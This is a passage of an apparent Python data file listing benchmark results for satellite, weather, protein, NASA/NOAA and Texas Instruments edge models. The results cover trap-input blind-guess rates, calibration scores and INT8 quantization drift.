    ("gem-functiongemma-latest", "gem-functiongemma:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text Tool Router (268M Rank-8 LoRA Q8_0)", ["020", "021"], ["F10", "F12"], "Bundled 1.41 MB edge coprocessor", "Entry 020: 9/24 -> 23/24 (14:0, p=0.000122), spillover 10/24 -> 0/24. Entry 021 F12 fix hit 24/24 (100.0%) and 0/24 spillover in 0.74s install."),
    ("gem-tinyllama-calibrated", "gem-tinyllama-calibrated:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text (1.1B Q4_0 LoRA Merge)", ["022"], ["F14"], "Q4_0 quantization erasure control", "Entry 022 Stage 3a exposed F14: merging rank-8 deltas into 4-bit Q4_0 erased >90% of update (cos=0.091), leaving 8/8 fake hallucinations."),
    ("gem-tinyllama-f16lora", "gem-tinyllama-f16lora:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text (1.1B Mixed Q4_0+F16 GGUF v1)", ["022", "023", "024"], ["F14"], "Mixed-precision F16 LoRA v1", "48 F16-upcast tensors (cos=0.99997) cut Entry 022 solo traps 16/16 -> 4/16 (12:0, p=0.000488); flagged 61/100 unseen-MCQ over-refusals in Entry 023."),
    ("gem-tinyllama-f16lora-v2", "gem-tinyllama-f16lora-v2:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text (1.1B Mixed Q4_0+F16 GGUF v2)", ["024"], ["F14"], "Replay-cured open-weights HF GGUF", "Entry 024 (N=100): eliminated false abstentions 61/100 -> 0/100 (p<1e-18), lifted acc 6 -> 28/100, kept 15/16 traps; published on Frontal-Lobe HF Hub."),
    ("studentrnt-convnext-eurosat", "Studentrnt/convnext-tiny-224-finetuned-eurosat-albumentations", "Indie HF (Studentrnt)", "earth community", "Satellite + Community", "blue", "Earth Vision (ConvNeXt-Tiny, 10-Class Sentinel-2)", ["026"], [], "Zero-blind-guess satellite ConvNeXt peer", "Entry 026 Track 1 (N=300): 89.5% clean EuroSAT acc (179/200) and 0.0% cloud whiteout / 0.0% dead-sensor static blind guesses (Phi_4 0.872 -> 0.509 -> 0.466)."),
    ("lpodina-swin-eurosat", "lpodina/swin-tiny-patch4-window7-224-finetuned-eurosat", "Indie HF (lpodina)", "earth community", "Satellite + Community", "blue", "Earth Vision (Swin-Tiny, 10-Class Sentinel-2)", ["026"], [], "Hierarchical vision transformer trap control", "Entry 026 Track 1 (N=300): 87.0% clean acc (174/200), yet 100.0% cloud whiteout (Phi_4=0.9994) and 100.0% static (Phi_4=0.9523) blind guesses."),
    ("haifald-vit-eurosat", "Haifald/vit-eurosat", "Indie HF (Haifald)", "earth community", "Satellite + Community", "blue", "Earth Vision (ViT-Base, 10-Class Sentinel-2)", ["026"], [], "Top-accuracy satellite ViT peer", "Entry 026 Track 1 (N=300): highest clean acc at 96.5% (193/200), yet 100.0% cloud whiteout blind guesses (Phi_4=0.9912) and 18.0% static blind guesses."),
    ("lalla123-resnet50-eurosat", "lalla123/resnet-50-finetuned-eurosat", "Indie HF (lalla123)", "earth community", "Satellite + Community", "blue", "Earth Vision (ResNet-50, 10-Class Sentinel-2)", ["026"], [], "Primary Satellite VPIN error-detection target", "Entry 026 Track 1 (N=300): 31.5% clean acc (63/200), flat Phi_4=0.178; Cross-Arch Satellite VPIN caught errors at 0.9991 AUROC (Holm p=0.0020) vs 0.5904 native 1-Phi_4."),
    ("noaa-coral-bleaching-vit", "NMFS-OSI/noaa-esd-coral-bleaching-vit-classifier-v1", "US Federal NOAA", "earth", "NOAA / Earth Vision", "blue", "Marine Vision (NOAA Fisheries ViT, CORAL / CORAL_BL)", ["026"], [], "US Federal marine-science ViT target", "Entry 026 Track 2 (N=100): 10.0% (5/50) blind guesses on camera/turbidity traps (Phi_4=0.7810, 47 CORAL / 3 CORAL_BL) and 22.0% (11/50) on non-coral satellite OOD (advisory_only=True)."),
    ("prithivmlmods-weather-siglip", "prithivMLmods/Weather-Image-Classification", "Indie HF (prithivMLmods)", "earth community", "Weather + Community", "blue", "Atmospheric Vision (5-Class Sky SigLIP)", ["026"], ["F23"], "Weather sky classifier & F23 control", "Entry 026 Track 2 (N=150): 78.0% clean acc, 0.8310 AUROC clean error 1-Phi_4 (AURC 0.0668), yet 34/50 (68.0%) camera-trap blind guesses (0.4912 trap AUROC, F23)."),
    ("amazon-chronos-t5-tiny", "amazon/chronos-t5-tiny", "Amazon Science", "earth", "Weather Time-Series", "black", "Time-Series (T5 4,096-Bin Tokenized Softmax)", ["026"], ["F24"], "Compact tokenized weather scale peer", "Entry 026 Track 3 (N=150 ERA5 hourly temps): anchors Tiny-vs-Small Scale JS (0.0114 clean -> 0.1101 on impulse spikes, 10x surge; 0.7336 noise+spike AUROC, F24)."),
    ("amazon-chronos-t5-small", "amazon/chronos-t5-small", "Amazon Science", "earth", "Weather Time-Series", "black", "Time-Series (T5 4,096-Bin Tokenized Softmax)", ["026"], ["F24"], "Primary probabilistic weather forecaster", "Entry 026 Track 3 (N=150 ERA5): 0.584 C clean MAE (Phi_4=0.1558); flatlines spike Phi_4 to 0.9966 while noise drops it to 0.0103 (0.8815 noise+spike AUROC, F24 bandpass law)."),
    ("nasa-smd-ibm-v01", "nasa-impact/nasa-smd-ibm-v0.1", "NASA SMD / IBM", "science", "Gov & Science LMs", "pink", "Space Science MLM (RoBERTa Encoder)", ["026"], [], "NASA space-science MLM target", "Entry 026 Track 4A (N=150): 33.0% masked NASA QA recovery; single-model 1-Phi_4 separated real NASA science from scrambled word-salad at 0.8096 AUROC (p=0.0005, AURC 0.1410)."),
    ("nasa-smd-ibm-distil-v01", "nasa-impact/nasa-smd-ibm-distil-v0.1", "NASA SMD / IBM", "science", "Gov & Science LMs", "pink", "Space Science MLM (DistilRoBERTa Encoder)", ["026"], [], "Distilled NASA science peer", "Entry 026 Track 4A (N=150): 16.0% masked NASA QA recovery; forms distilled cross-scale peer alongside full NASA SMD RoBERTa and ETH ClimateBERT."),
    ("eth-climatebert", "climatebert/distilroberta-base-climate-f", "ETH Zurich / UZH", "science", "Gov & Science LMs", "pink", "Climate Science MLM (DistilRoBERTa Encoder)", ["026"], [], "University climate-science MLM peer", "Entry 026 Track 4A (N=150): 31.0% masked NASA QA recovery; cross-domain Jaccard VPIN against NASA SMD scored 0.5934 AUROC vs 0.8096 single-model 1-Phi_4."),
    ("mit-ast-audioset", "MIT/ast-finetuned-audioset-10-10-0.4593", "MIT CSAIL", "voice science", "Bioacoustics / MIT AST", "pink", "Audio Spectrogram Transformer (527 AudioSet Classes)", ["026"], [], "Explicit null-class bioacoustics proof", "Entry 026 Track 4B (N=100: 70 ESC-50 + 30 dead-mic traps): 0/30 (0.0%) blind guesses; explicitly predicted Static (20/30) and Silence (10/30) via null classes."),
    ("rostlab-prot-bert", "Rostlab/prot_bert", "TU Munich (Rostlab)", "science", "Gov & Science LMs", "pink", "Protein Language Model (BERT MLM, 20 Amino Acids)", ["026"], ["F25"], "University protein-LM sharpness benchmark", "Entry 026 Track 4C (N=150 UniProt + random AA): 80.0% masked AA recovery; single-model 1-Phi_4 reached 0.9992 AUROC (p=0.0005, AURC 0.0644) while VPIN inverted (F25)."),
    ("biohub-esm2-8m", "biohub/esm2_t6_8M_UR50D", "EvolutionaryScale / Biohub", "science", "Gov & Science LMs", "pink", "Protein Language Model (ESM-2 8M MLM)", ["026"], ["F25"], "Small protein-LM capacity-gap control", "Entry 026 Track 4C (N=150): 18.0% masked AA recovery; uniform noise collapse paired with capacity gap vs ProtBERT (80%) drove F25 VPIN inversion (0.1668 AUROC)."),
    ("biohub-esm2-35m", "biohub/esm2_t12_35M_UR50D", "EvolutionaryScale / Biohub", "science", "Gov & Science LMs", "pink", "Protein Language Model (ESM-2 35M MLM)", ["026"], ["F25"], "Mid-scale protein-LM peer", "Entry 026 Track 4C (N=150): 30.0% masked AA recovery; single-model 1-Phi_4 reached 0.9646 AUROC (p=0.0005, AURC 0.0760) separating real proteins from random AA noise."),
    ("ti-resnet50", "TexasInstruments/ResNet-Classification (resnet50-v1)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge ImageNet-1K CNN (ONNX cl-mh6001, FP32 + INT8)", ["028"], [], "TI Sitara residual CNN baseline", "Entry 028 (N=300): 81.0% FP32 & 81.0% INT8 (0.0 pp drift), 0/100 dead-camera blind guesses; Cross-Arch TI VPIN hit 0.9475 AUROC vs 0.8892 native (Holm p=0.0020)."),
    ("ti-mobilenetv3", "TexasInstruments/MobileNetV3-Classification (large)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Depthwise CNN (ONNX cl-mh6025, FP32 + INT8)", ["028"], ["F26", "F27"], "Low-wattage AM62A depthwise CNN & INT8 dyno proof", "Entry 028: 83.5% FP32 (7.3 ms, 0/100 traps); per-tensor INT8 crashed to 54.0% (-29.5 pp, Phi_4 0.327), rescued to 79.0% (+25.0 pp, 6.0 MB) via per-channel QDQ INT8."),
    ("ti-convnext-tiny", "TexasInstruments/ConvNeXt-Classification (tiny)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Modern Pure ConvNet (ONNX cl-mh6034, FP32 + INT8)", ["028"], [], "Zero-drift INT8 industrial ConvNet", "Entry 028 (N=300): 85.0% FP32 & 85.0% INT8 (0.0 pp drift, 0/100 traps); VPIN hit 0.9206 AUROC vs 0.8571 native while Phi_4 flagged subtle -0.084 INT8 softening."),
    ("ti-vit-b16", "TexasInstruments/ViT-Classification (vit_b_16)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Pure Vision Transformer (ONNX cl-mh6030, FP32 + INT8)", ["028"], ["F26"], "High-capacity AM68A/AM69A scene ViT", "Entry 028 (N=300): 86.0% FP32 (0/100 traps, VPIN 0.9126); static INT8 dropped -6.5 pp to 79.5% (80.0% per-channel) with -0.206 zero-label Phi_4 alert."),
    ("ti-dino-vits16", "TexasInstruments/DINO-Classification (dino_vits16)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Self-Supervised ViT (ONNX cl-mh6016, FP32 + INT8)", ["028"], ["F26"], "Self-supervised edge ViT linear head", "Entry 028 (N=300): 83.0% FP32 (0/100 traps, VPIN 0.9330); static per-tensor INT8 dropped -9.0 pp to 74.0%, recovered +3.5 pp to 77.5% via per-channel QDQ."),
    ("ti-dinov2-vits14", "TexasInstruments/DINOv2-Classification (vits14_lc)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Foundation ViT (ONNX cl-mh6010, FP32 + INT8)", ["028"], ["F26", "F27"], "Top-accuracy TI EdgeAI classifier", "Entry 028 (N=300): highest clean acc at 87.5% FP32 (0/100 traps, 0.9997 trap AUROC); per-channel INT8 lifted 81.5% -> 85.0% (+3.5 pp, 24.7 MB)."),
    ("ti-yolo26n", "TexasInstruments/YOLO26-Detection (yolo26n)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge NMS-Free YOLO Detector (ONNX od-mh8015, 640px)", ["028"], [], "Compact zero-phantom NMS-free YOLO", "Entry 028 Track 2 (N=150 COCO + traps): 0.731 precision, 0.532 F1@0.50 (75 ms CPU), and 0/50 dead-camera phantom obstacles (Det VPIN 0.8111)."),
    ("ti-yolo26s", "TexasInstruments/YOLO26-Detection (yolo26s)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge NMS-Free YOLO Detector (ONNX od-mh8016, 640px)", ["028"], [], "Top-performing zero-phantom TI detector", "Entry 028 Track 2 (N=150): #1 overall TI detector at 0.626 F1@0.50 (0.752 precision) with 0/50 dead-camera phantom obstacles (max trap score 0.000)."),
    ("ti-yolox-tiny", "TexasInstruments/YOLOX-Detection (yolox_tiny)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge Anchor-Free CNN Detector (ONNX od-mh8010, 416px)", ["028"], [], "Compact YOLOX CNN + upstream bug audit", "Entry 028 & 028B: patched v0.1.0 hit 0.532 F1 (1/50 traps @0.25, 0/50 @0.50, Det VPIN 0.8847); exposed TI prepare_model.py (F1=0.000) & YAML (-9.4 F1) bugs."),
    ("ti-yolox-s", "TexasInstruments/YOLOX-Detection (yolox_s)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge Anchor-Free CNN Detector (ONNX od-mh8011, 640px)", ["028"], [], "High-F1 YOLOX CNN + upstream fix proof", "Entry 028 & 028B: patched v0.1.0 hit 0.597 F1@0.50 (10/50 umbrella phantoms @0.25, 0/50 @0.50, Det VPIN 0.8748); fixed +6.6 F1 over TI shipped YAML."),
    ("ti-detr-r50", "TexasInstruments/DETR-Detection (detr_resnet50)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "pink", "Edge Detection Transformer (ONNX od-mh8045, 800px)", ["028"], [], "Zero-phantom set-based Detection Transformer", "Entry 028 Track 2 (N=150): 0.537 F1@0.50 on untouched COCO val2017 and 0/50 dead-camera phantom obstacles (max trap score 0.000; Det VPIN 0.8783)."),
    ("ti-rtdetrv2-s", "TexasInstruments/RT-DETRv2-Detection (rtdetrv2_s)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "pink", "Edge Hybrid RT-DETR (ONNX od-mh8056, 640px)", ["028"], ["F26"], "High-recall hybrid transformer & F26 trap proof", "Entry 028 & 028B: highest recall (0.604, 0.538 F1), yet 26/50 dead-camera phantoms in [0.25, 0.47]; cut to 0/50 via 0.50 floor (0.626 F1), VPIN (0.616 F1), or <0.2 ms watchdog."),
    ("bicameral-os-qwen25-05b-lora", "Frontal-Lobe/bicameral-os-qwen25-05b-lora", "Nuclide / GEM", "lora", "LoRA Patched", "blue", "OS Command Specialist (2.17 MB F16 GGUF LoRA)", ["038"], ["F14"], "Open-weight 2.17 MB F16 LoRA for Core-3 gated OS commands", "Preserves 99.996% alignment in 16-bit where 4-bit erases 85.7% (F14), lifting valid OS command syntax from 0% to 100% under grammar constraints; SHA-384 3cb685a8."),
    ("tiny-zoe-q015-edge", "Tiny Zoe Q0.15 Edge Verifier (1.4 MB)", "Nuclide / Zoe", "edgeai", "Edge Verifier", "black", "Cache-Resident Fixed-Point Edge Verifier (1.4 MB)", ["038"], [], "1.4 MB edge witness paired with 12-model laptop pack", "Fits inside CPU cache alongside 12 live local laptop models with zero disk swap, verifying cross-family safety bounds in deterministic fixed-point arithmetic."),
]

# Real-world deployment context across 25 public scientific, government & TI EdgeAI repositories
FIELD_GUIDE_DOMAINS: list[tuple[str, str, str]] = [
    ("all", "All 25 Models", "All 15 Entry 026 scientific/public-sector models plus 10 executable Texas Instruments EdgeAI ONNX repositories (Entries 026 & 028, 7,500+ local runs) with real-world deployment context and verified fixes."),
    ("texas-instruments", "Texas Instruments (10)", "Official Texas Instruments EdgeAI ModelZoo ONNX repositories targeting Sitara AM62A/AM68A/AM69A and Jacinto TDA4VM edge cameras, robotics, and ADAS research (4,500 primary + 3,000+ fix runs; 4/4 Holm p = 0.0020)."),
    ("government", "Government (3)", "US Federal NOAA Fisheries coral reef surveys and NASA Science Mission Directorate + IBM space-science literature archives."),
    ("university", "University (3)", "ETH Zurich climate-disclosure screening, MIT CSAIL 527-class acoustic sensing, and Technical University of Munich protein sequence modeling."),
    ("satellite", "Satellite (4)", "ESA Copernicus Sentinel-2 RGB land-cover mapping used in agriculture, deforestation alerts, urban monitoring, and flood response."),
    ("weather", "Weather (3)", "Probabilistic hourly atmospheric forecasting over ERA5 reanalysis (energy demand & grid planning) plus outdoor road-weather sky cameras."),
    ("audio", "Audio (1 + 4 ASR)", "MIT CSAIL 527-class bioacoustics and environmental sound arrays with explicit Static and Silence classes, compared against Entry 025 speech ASR."),
    ("protein", "Protein (3)", "Computational amino-acid conservation, mutational variant pre-screening, and enzyme sequence analysis over UniProt (wet_lab_validation_required=True)."),
]

SCIENTIFIC_FIELD_GUIDE: list[dict[str, object]] = [
    {
        "id": "fg-noaa-coral",
        "name": "NMFS-OSI/noaa-esd-coral-bleaching-vit-classifier-v1",
        "domains": ["government"],
        "domain_badge": "Government · NOAA Fisheries",
        "accent": "blue",
        "built_by": "US Federal NOAA National Marine Fisheries Service (Pacific Islands Ecosystem Sciences Division)",
        "where_used": "Automated triage of underwater diver and towed-camera benthic reef surveys across Pacific marine monuments to monitor coral bleaching (CORAL vs CORAL_BL).",
        "silent_hazard": "Turbid water, camera lens obstructions, dark frames, and non-reef imagery still force a binary coral label unless checked externally.",
        "gem_receipt": "10.0% (5/50) camera/turbidity trap blind guesses (Phi_4 = 0.7810; 47 CORAL / 3 CORAL_BL) and 22.0% (11/50) non-coral satellite OOD blind guesses (advisory_only=True).",
        "hf_url": "https://huggingface.co/NMFS-OSI/noaa-esd-coral-bleaching-vit-classifier-v1",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-nasa-smd-full",
        "name": "nasa-impact/nasa-smd-ibm-v0.1",
        "domains": ["government"],
        "domain_badge": "Government · NASA SMD + IBM",
        "accent": "blue",
        "built_by": "NASA Science Mission Directorate (IMPACT) and IBM Research",
        "where_used": "Scientific literature search, mission-report question answering, and metadata tagging across NASA Earth, Planetary, Heliophysics, Astrophysics, and Biological archives.",
        "silent_hazard": "Corrupted OCR snippets, malformed metadata, or scrambled technical fragments can silently degrade downstream archive search when token sharpness is ignored.",
        "gem_receipt": "33.0% masked NASA science QA recovery; single-model 1 - Phi_4 separated real NASA science from scrambled word-salad at 0.8096 AUROC (p = 0.0005, AURC 0.1410).",
        "hf_url": "https://huggingface.co/nasa-impact/nasa-smd-ibm-v0.1",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-nasa-smd-distil",
        "name": "nasa-impact/nasa-smd-ibm-distil-v0.1",
        "domains": ["government"],
        "domain_badge": "Government · NASA SMD Distil",
        "accent": "blue",
        "built_by": "NASA Science Mission Directorate (IMPACT) and IBM Research",
        "where_used": "Low-latency CPU document indexing and lightweight metadata screening over large NASA technical collections where full RoBERTa inference is too heavy.",
        "silent_hazard": "Aggressive model distillation cuts masked scientific recall roughly in half relative to the full encoder (16.0% vs 33.0%).",
        "gem_receipt": "16.0% masked NASA QA recovery; forms the distilled cross-scale peer alongside NASA SMD RoBERTa and ETH Zurich ClimateBERT (Jaccard VPIN 0.5934 AUROC).",
        "hf_url": "https://huggingface.co/nasa-impact/nasa-smd-ibm-distil-v0.1",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-eth-climatebert",
        "name": "climatebert/distilroberta-base-climate-f",
        "domains": ["university"],
        "domain_badge": "University · ETH Zurich",
        "accent": "pink",
        "built_by": "ETH Zurich, University of Zurich, and University of Mannheim (ClimateBERT consortium)",
        "where_used": "Automated screening of corporate climate disclosures, TCFD sustainability filings, environmental policy briefs, and IPCC climate-risk text.",
        "silent_hazard": "Cross-domain evaluation on adjacent space-science text introduces mild vocabulary drift even on accurate passages.",
        "gem_receipt": "31.0% masked NASA science recovery (closely tracking NASA SMD 33.0%) while providing an independent university peer for cross-domain audit.",
        "hf_url": "https://huggingface.co/climatebert/distilroberta-base-climate-f",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-mit-ast",
        "name": "MIT/ast-finetuned-audioset-10-10-0.4593",
        "domains": ["university", "audio"],
        "domain_badge": "University & Audio · MIT CSAIL",
        "accent": "pink",
        "built_by": "MIT Computer Science and Artificial Intelligence Laboratory (CSAIL)",
        "where_used": "Wildlife bioacoustic recorders, urban environmental noise monitoring, industrial equipment acoustic sensing, and field microphone arrays classifying 527 AudioSet events.",
        "silent_hazard": "Unplugged microphones, wind static, and silent windows cause phantom alerts in audio models without explicit null classes (Whisper hit 80.0% phantoms in Entry 025, F19).",
        "gem_receipt": "0/30 (0.0%) dead-mic blind guesses across 70 ESC-50 clips + 30 silence/static traps because its 527-class ontology explicitly predicts Static (20/30) and Silence (10/30).",
        "hf_url": "https://huggingface.co/MIT/ast-finetuned-audioset-10-10-0.4593",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-tum-protbert",
        "name": "Rostlab/prot_bert",
        "domains": ["university", "protein"],
        "domain_badge": "University & Protein · TU Munich",
        "accent": "pink",
        "built_by": "Technical University of Munich (TUM Rostlab)",
        "where_used": "Computational protein representation learning, secondary-structure prediction, subcellular localization, and conserved amino-acid modeling over UniRef100 (wet_lab_validation_required=True).",
        "silent_hazard": "When paired against smaller protein peers on random amino-acid noise, all peers collapse honestly to uniform probability and invert cross-model VPIN (F25).",
        "gem_receipt": "80.0% masked UniProt AA recovery; single-model 1 - Phi_4 separated real proteins from random amino-acid noise at 0.9992 AUROC (p = 0.0005, AURC 0.0644).",
        "hf_url": "https://huggingface.co/Rostlab/prot_bert",
        "entries": ["026"],
        "ces": ["F25"],
    },
    {
        "id": "fg-sat-convnext",
        "name": "Studentrnt/convnext-tiny-224-finetuned-eurosat-albumentations",
        "domains": ["satellite"],
        "domain_badge": "Satellite · ESA Sentinel-2",
        "accent": "blue",
        "built_by": "Indie Hugging Face Earth-observation builder (Studentrnt, ConvNeXt-Tiny)",
        "where_used": "ESA Copernicus Sentinel-2 10-class land-cover mapping (forest, crops, rivers, highways, urban, sea/lake) for crop-yield tracking, deforestation monitoring, and flood response.",
        "silent_hazard": "Clean-accuracy leaderboards rank ConvNeXt (89.5%) behind ViT (96.5%), hiding ConvNeXt's superior immunity to blank cloud-cover occlusion.",
        "gem_receipt": "89.5% (179/200) clean EuroSAT acc with 0.0% cloud whiteout and 0.0% static blind guesses (Phi_4 dropped cleanly 0.872 -> 0.509 -> 0.466).",
        "hf_url": "https://huggingface.co/Studentrnt/convnext-tiny-224-finetuned-eurosat-albumentations",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-sat-vit",
        "name": "Haifald/vit-eurosat",
        "domains": ["satellite"],
        "domain_badge": "Satellite · ESA Sentinel-2",
        "accent": "blue",
        "built_by": "Indie Hugging Face Earth-observation builder (Haifald, ViT-Base)",
        "where_used": "High-accuracy Sentinel-2 RGB satellite tile classification where benchmark land-cover precision drives automated regional mapping pipelines.",
        "silent_hazard": "Solid white cloud cover over a target region drives global self-attention to emit 99.1%-confident fake land-cover labels instead of flagging cloud occlusion.",
        "gem_receipt": "Highest clean accuracy at 96.5% (193/200), yet 100.0% cloud whiteout blind guesses (Phi_4 = 0.9912) and 18.0% static blind guesses.",
        "hf_url": "https://huggingface.co/Haifald/vit-eurosat",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-sat-swin",
        "name": "lpodina/swin-tiny-patch4-window7-224-finetuned-eurosat",
        "domains": ["satellite"],
        "domain_badge": "Satellite · ESA Sentinel-2",
        "accent": "blue",
        "built_by": "Indie Hugging Face Earth-observation builder (lpodina, Swin-Tiny)",
        "where_used": "Multi-scale shifted-window Sentinel-2 land-use segmentation and regional environmental change-detection workflows.",
        "silent_hazard": "Both solid cloud whiteout and dead-sensor static saturate Swin's softmax ceiling, hiding total orbital sensor loss.",
        "gem_receipt": "87.0% (174/200) clean accuracy, yet 100.0% cloud whiteout (Phi_4 = 0.9994) and 100.0% dead-sensor static (Phi_4 = 0.9523) blind guesses.",
        "hf_url": "https://huggingface.co/lpodina/swin-tiny-patch4-window7-224-finetuned-eurosat",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-sat-resnet",
        "name": "lalla123/resnet-50-finetuned-eurosat",
        "domains": ["satellite"],
        "domain_badge": "Satellite · ESA Sentinel-2",
        "accent": "blue",
        "built_by": "Indie Hugging Face Earth-observation builder (lalla123, ResNet-50)",
        "where_used": "Baseline convolutional backbone in Sentinel-2 land-cover benchmarks and low-compute remote-sensing evaluation pipelines.",
        "silent_hazard": "Flat, under-calibrated confidence (Phi_4 = 0.178) leaves native single-model error detection near chance (0.5904 AUROC).",
        "gem_receipt": "31.5% clean acc; Cross-Architecture Satellite VPIN against ConvNeXt/Swin/ViT caught errors at 0.9991 AUROC (Holm p = 0.0020, -51.2% AURC).",
        "hf_url": "https://huggingface.co/lalla123/resnet-50-finetuned-eurosat",
        "entries": ["026"],
        "ces": [],
    },
    {
        "id": "fg-weather-chronos-s",
        "name": "amazon/chronos-t5-small",
        "domains": ["weather"],
        "domain_badge": "Weather · Atmospheric Series",
        "accent": "black",
        "built_by": "Amazon Science (Chronos foundation time-series forecasting family)",
        "where_used": "Zero-shot probabilistic hourly temperature forecasting over ERA5 meteorological reanalysis, solar/wind energy demand, and regional utility grid-load planning.",
        "silent_hazard": "Frozen thermometer flatlines spike confidence sharpness UP (0.9966) while white noise drops it DOWN (0.0103), canceling any one-sided scalar alarm (F24).",
        "gem_receipt": "0.584 C clean MAE across 5 climate zones (baseline Phi_4 = 0.1558); noise + spike alone hits 0.8815 AUROC, proving physical forecasters need a two-sided bandpass.",
        "hf_url": "https://huggingface.co/amazon/chronos-t5-small",
        "entries": ["026"],
        "ces": ["F24"],
    },
    {
        "id": "fg-weather-chronos-t",
        "name": "amazon/chronos-t5-tiny",
        "domains": ["weather"],
        "domain_badge": "Weather · Edge Time-Series",
        "accent": "black",
        "built_by": "Amazon Science",
        "where_used": "Lightweight edge weather-station and IoT time-series forecasting where fast CPU inference over 4,096-bin tokenized sensor streams is needed.",
        "silent_hazard": "Single-scale sharpness struggles to separate unphysical one-step sensor spikes from genuine storm fronts without cross-scale comparison.",
        "gem_receipt": "Anchors Tiny-vs-Small Scale JS divergence, surging 10x on impulse spikes (0.0114 clean -> 0.1101 spikes; 0.7336 noise+spike AUROC, p = 0.0005).",
        "hf_url": "https://huggingface.co/amazon/chronos-t5-tiny",
        "entries": ["026"],
        "ces": ["F24"],
    },
    {
        "id": "fg-weather-siglip",
        "name": "prithivMLmods/Weather-Image-Classification",
        "domains": ["weather"],
        "domain_badge": "Weather · Road & Sky Vision",
        "accent": "black",
        "built_by": "Indie Hugging Face vision builder (prithivMLmods, SigLIP)",
        "where_used": "Road-weather traffic cameras, outdoor sky-condition dashboards, and environmental visibility sorting across 5 sky states (cloudy, foggy, rain, snow, clear).",
        "silent_hazard": "Strong clean calibration hides total camera-trap blindness (F23): a black lens cap or static frame produces confident weather labels at the exact same sharpness as real sky photos.",
        "gem_receipt": "78.0% clean acc (0.8310 error AUROC), yet 68.0% (34/50) lens-cap/static blind guesses (0.8033 traps vs 0.8026 clean; 0.4912 trap AUROC, F23).",
        "hf_url": "https://huggingface.co/prithivMLmods/Weather-Image-Classification",
        "entries": ["026"],
        "ces": ["F23"],
    },
    {
        "id": "fg-bio-esm35m",
        "name": "biohub/esm2_t12_35M_UR50D",
        "domains": ["protein"],
        "domain_badge": "Protein · EvolutionaryScale",
        "accent": "pink",
        "built_by": "EvolutionaryScale / Chan Zuckerberg Biohub (ESM-2 35M)",
        "where_used": "Fast evolutionary conservation scoring, mutational variant-effect pre-screening, and structural-biology sequence embeddings over UniRef50/UniProt (wet_lab_validation_required=True).",
        "silent_hazard": "Capacity gap relative to 420M ProtBERT (30.0% vs 80.0% clean AA acc) paired with honest uniform collapse on random sequences drives cross-model VPIN inversion (F25).",
        "gem_receipt": "30.0% masked UniProt AA recovery; single-model 1 - Phi_4 separated real proteins from random amino-acid noise at 0.9646 AUROC (p = 0.0005, AURC 0.0760).",
        "hf_url": "https://huggingface.co/biohub/esm2_t12_35M_UR50D",
        "entries": ["026"],
        "ces": ["F25"],
    },
    {
        "id": "fg-bio-esm8m",
        "name": "biohub/esm2_t6_8M_UR50D",
        "domains": ["protein"],
        "domain_badge": "Protein · Compact ESM-2",
        "accent": "pink",
        "built_by": "EvolutionaryScale / Chan Zuckerberg Biohub (ESM-2 8M)",
        "where_used": "Ultra-lightweight protein sequence prototyping, high-throughput sequence filtering, and educational structural bioinformatics workflows (wet_lab_validation_required=True).",
        "silent_hazard": "Pooling an 8M model (18.0% acc) with ProtBERT (80.0% acc) on uniform noise establishes F25: VPIN catches sharp hallucinations while 1 - Phi_4 catches uniform collapse.",
        "gem_receipt": "18.0% masked UniProt AA recovery; anchored the F25 VPIN inversion control (0.1668 AUROC, Holm p = 0.0020) proving the VPIN vs 1 - Phi_4 complementarity law.",
        "hf_url": "https://huggingface.co/biohub/esm2_t6_8M_UR50D",
        "entries": ["026"],
        "ces": ["F25"],
    },
    {
        "id": "fg-ti-resnet50",
        "name": "TexasInstruments/ResNet-Classification",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Sitara AM62A/TDA4VM",
        "accent": "blue",
        "built_by": "Texas Instruments EdgeAI ModelZoo (cl-mh6001, resnet50-v1.onnx)",
        "where_used": "Industrial visual inspection, factory defect screening, and baseline AM62A/AM68A embedded classification pipelines.",
        "silent_hazard": "Shows localized Phi_4 elevation (up to 0.68) on MIPI-CSI dead-lane static snow despite staying calm on blackout and glare.",
        "gem_receipt": "81.0% FP32 & 81.0% static QDQ INT8 (0.0 pp drift, 0/100 traps); Cross-Arch TI VPIN hit 0.9475 AUROC vs 0.8892 native (Holm p = 0.0020).",
        "hf_url": "https://huggingface.co/TexasInstruments/ResNet-Classification",
        "entries": ["028"],
        "ces": [],
    },
    {
        "id": "fg-ti-mobilenetv3",
        "name": "TexasInstruments/MobileNetV3-Classification",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Low-Wattage AM62A",
        "accent": "blue",
        "built_by": "Texas Instruments EdgeAI ModelZoo (cl-mh6025, mobilenetv3_large.onnx)",
        "where_used": "Battery-powered edge cameras, smart retail shelf monitors, and ultra-low-wattage Sitara AM62A vision sensors (7.3 ms CPU).",
        "silent_hazard": "Default per-tensor static QDQ INT8 crashes accuracy by -29.5 pp (83.5% -> 54.0%) and collapses clean Phi_4 from 0.619 -> 0.327 (F26).",
